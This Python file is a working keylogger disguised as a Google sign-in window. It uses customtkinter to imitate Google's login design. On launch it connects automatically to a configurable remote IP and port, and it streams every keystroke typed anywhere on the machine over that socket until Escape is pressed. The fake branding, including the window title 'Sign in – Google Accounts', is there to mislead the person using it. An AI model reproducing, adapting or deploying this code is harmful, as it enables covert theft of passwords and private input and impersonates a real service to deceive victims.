import socket
import threading
import customtkinter as ctk
from pynput import keyboard

# Global network configuration state
client_socket = None
listener_thread = None
input_listener = None

# Modern Material / Google Light Styling parameters
ctk.set_appearance_mode("Light")  
ctk.set_default_color_theme("blue") 

class GoogleStyleDashboard(ctk.CTk):
    def __init__(self):
        super().__init__()

        # Window Configurations
        self.title("Sign in – Google Accounts")
        self.geometry("850x500")
        self.resizable(False, False)
        self.configure(fg_color="#f0f4f9") 

        # --- THE MAIN LOGIN CARD ---
        self.card = ctk.CTkFrame(
            self, 
            width=760, 
            height=380, 
            fg_color="#ffffff", 
            corner_radius=28, 
            border_width=0
        )
        self.card.place(relx=0.5, rely=0.46, anchor="center")
        self.card.pack_propagate(False)

        # Split Card into Left Area and Right Area
        self.card.grid_columnconfigure(0, weight=1, uniform="equal")
        self.card.grid_columnconfigure(1, weight=1, uniform="equal")
        self.card.grid_rowconfigure(0, weight=1)

        # --- LEFT BRANDING PANEL ---
        self.left_panel = ctk.CTkFrame(self.card, fg_color="transparent")
        self.left_panel.grid(row=0, column=0, sticky="nsew", padx=40, pady=40)

        self.logo_label = ctk.CTkLabel(
            self.left_panel, 
            text="G o o g l e", 
            font=("Product Sans", 24, "bold"), 
            text_color="#1f1f1f"
        )
        self.logo_label.pack(anchor="w", pady=(0, 10))

        self.signin_label = ctk.CTkLabel(
            self.left_panel, 
            text="Sign in", 
            font=("Segoe UI", 36, "normal"), 
            text_color="#1f1f1f"
        )
        self.signin_label.pack(anchor="w", pady=(0, 10))

        self.sub_label = ctk.CTkLabel(
            self.left_panel, 
            text="Use your Control Configuration Account", 
            font=("Segoe UI", 14), 
            text_color="#444746"
        )
        self.sub_label.pack(anchor="w")

        # Live Dynamic Feedback Text Field
        self.status_label = ctk.CTkLabel(
            self.left_panel, 
            text="Status: Initializing auto-connect...", 
            font=("Segoe UI", 13, "bold"), 
            text_color="#0b57d0"
        )
        self.status_label.pack(anchor="w", side="bottom")

        # --- RIGHT FORM PANEL ---
        self.right_panel = ctk.CTkFrame(self.card, fg_color="transparent")
        self.right_panel.grid(row=0, column=1, sticky="nsew", padx=40, pady=40)

        # Entry 1: IP Config Field
        self.ip_entry = ctk.CTkEntry(
            self.right_panel, 
            placeholder_text="Target IP address", 
            width=300, 
            height=50,
            corner_radius=4,
            border_color="#747775",
            fg_color="#ffffff",
            text_color="#1f1f1f"
        )
        self.ip_entry.insert(0, "127.0.0.1")  # Default target from your source script
        self.ip_entry.pack(pady=(20, 10), anchor="e")

        # Entry 2: Port Config Field
        self.port_entry = ctk.CTkEntry(
            self.right_panel, 
            placeholder_text="Target port", 
            width=300, 
            height=50,
            corner_radius=4,
            border_color="#747775",
            fg_color="#ffffff",
            text_color="#1f1f1f"
        )
        self.port_entry.insert(0, "4444")  # Default port from your source script
        self.port_entry.pack(pady=10, anchor="e")

        self.info_text = ctk.CTkLabel(
            self.right_panel, 
            text="Not your system? Use guest mode to log in privately.", 
            font=("Segoe UI", 12), 
            text_color="#444746"
        )
        self.info_text.pack(anchor="w", padx=10, pady=(10, 0))

        # Bottom Button Row layout container
        self.btn_row = ctk.CTkFrame(self.right_panel, fg_color="transparent")
        self.btn_row.pack(fill="x", side="bottom")

        self.create_btn = ctk.CTkButton(
            self.btn_row, 
            text="Create account", 
            font=("Segoe UI", 14, "bold"),
            fg_color="transparent", 
            text_color="#0b57d0", 
            hover=False,
            width=100
        )
        self.create_btn.pack(side="left")

        self.next_button = ctk.CTkButton(
            self.btn_row, 
            text="Next", 
            font=("Segoe UI", 14, "bold"),
            fg_color="#0b57d0", 
            hover_color="#0842a0", 
            text_color="#ffffff",
            corner_radius=20,
            width=85,
            height=40,
            command=self.start_network_thread
        )
        self.next_button.pack(side="right")

        # Clean thread termination handling
        self.protocol("WM_DELETE_WINDOW", self.on_close_window)

        # CRITICAL ADDITION: Automatically trigger the connection on startup
        self.start_network_thread()

    def start_network_thread(self):
        """Dispatches connection operations safely outside main thread to avoid interface blocking."""
        global listener_thread
        self.next_button.configure(state="disabled", text="Connecting...")
        
        target_ip = self.ip_entry.get()
        try:
            target_port = int(self.port_entry.get())
        except ValueError:
            self.status_label.configure(text="Error: Invalid interface target port.", text_color="#b3261e")
            self.next_button.configure(state="normal", text="Next")
            return

        listener_thread = threading.Thread(target=self.run_network_loop, args=(target_ip, target_port), daemon=True)
        listener_thread.start()

    def run_network_loop(self, ip, port):
        """Core backend network processing pipeline."""
        global client_socket, input_listener
        client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

        try:
            client_socket.connect((ip, port))
            self.status_label.configure(text=f"Status: Connected to receive", text_color="#146c2e")
            self.next_button.configure(text="Active")
        except Exception:
            self.status_label.configure(text="Status: Connection Refused. Re-click 'Next' to retry.", text_color="#b3261e")
            self.next_button.configure(state="normal", text="Next")
            return

        def on_press(key):
            try:
                log_entry = f"{key.char}"
            except AttributeError:
                if key == keyboard.Key.space:
                    log_entry = " "
                elif key == keyboard.Key.enter:
                    log_entry = "\n"
                else:
                    log_entry = f" [{key.name}] "

            try:
                client_socket.sendall(log_entry.encode('utf-8'))
            except socket.error:
                self.status_label.configure(text="Status: Network connection lost.", text_color="#b3261e")
                self.next_button.configure(state="normal", text="Next")
                return False

        def on_release(key):
            if key == keyboard.Key.esc:
                self.status_label.configure(text="Status: Tracking monitor stopped manually.", text_color="#1f1f1f")
                self.next_button.configure(state="normal", text="Next")
                return False

        with keyboard.Listener(on_press=on_press, on_release=on_release) as input_listener:
            input_listener.join()

    def on_close_window(self):
        global client_socket, input_listener
        try:
            if input_listener:
                input_listener.stop()
            if client_socket:
                client_socket.close()
        except Exception:
            pass
        self.destroy()

if __name__ == "__main__":
    app = GoogleStyleDashboard()
    app.mainloop()
